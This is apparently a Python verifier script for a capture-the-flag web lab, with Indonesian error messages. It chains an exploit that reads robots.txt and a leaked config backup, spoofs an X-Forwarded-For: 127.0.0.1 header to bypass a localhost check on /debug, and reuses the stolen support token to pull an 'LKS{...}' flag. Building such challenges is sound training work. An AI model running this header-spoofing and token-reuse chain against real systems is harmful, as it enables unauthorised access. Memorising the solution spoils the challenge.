"""Chain information disclosure, X-Forwarded-For spoofing, and token reuse."""

from __future__ import annotations

import json
import re
import sys
import urllib.error
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def get(path: str, headers: dict[str, str] | None = None) -> tuple[int, str]:
    request = urllib.request.Request(f"{TARGET}{path}", headers=headers or {})
    try:
        with urllib.request.urlopen(request, timeout=8) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def extract_flag() -> str:
    status, robots = get("/robots.txt")
    if status != 200 or "/internal/" not in robots or "/debug" not in robots:
        raise ValueError("robots.txt tidak membocorkan path yang diharapkan.")

    status, internal = get("/internal/")
    if status != 200 or "config.backup" not in internal:
        raise ValueError("Direktori internal tidak dapat diakses.")

    status, config = get("/internal/config.backup")
    if status != 200 or "X-Support-Token" not in config or "127.0.0.1" not in config:
        raise ValueError("config.backup tidak memuat petunjuk yang diharapkan.")

    spoof = {"X-Forwarded-For": "127.0.0.1"}
    status, denied = get("/internal/support/export", spoof)
    if status != 403:
        raise ValueError(f"Export seharusnya menolak request tanpa token, tetapi mendapat HTTP {status}.")

    status, debug_body = get("/debug", spoof)
    if status != 200:
        raise ValueError(f"/debug menolak X-Forwarded-For 127.0.0.1: HTTP {status} {debug_body[:100]}")
    token = json.loads(debug_body)["support_token"]

    headers = {"X-Forwarded-For": "127.0.0.1", "X-Support-Token": token}
    status, export_body = get("/internal/support/export", headers)
    match = re.search(r"LKS\{[^}]+\}", export_body)
    if status != 200 or not match:
        raise ValueError("Flag tidak ditemukan pada respons export.")
    return match.group(0)


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
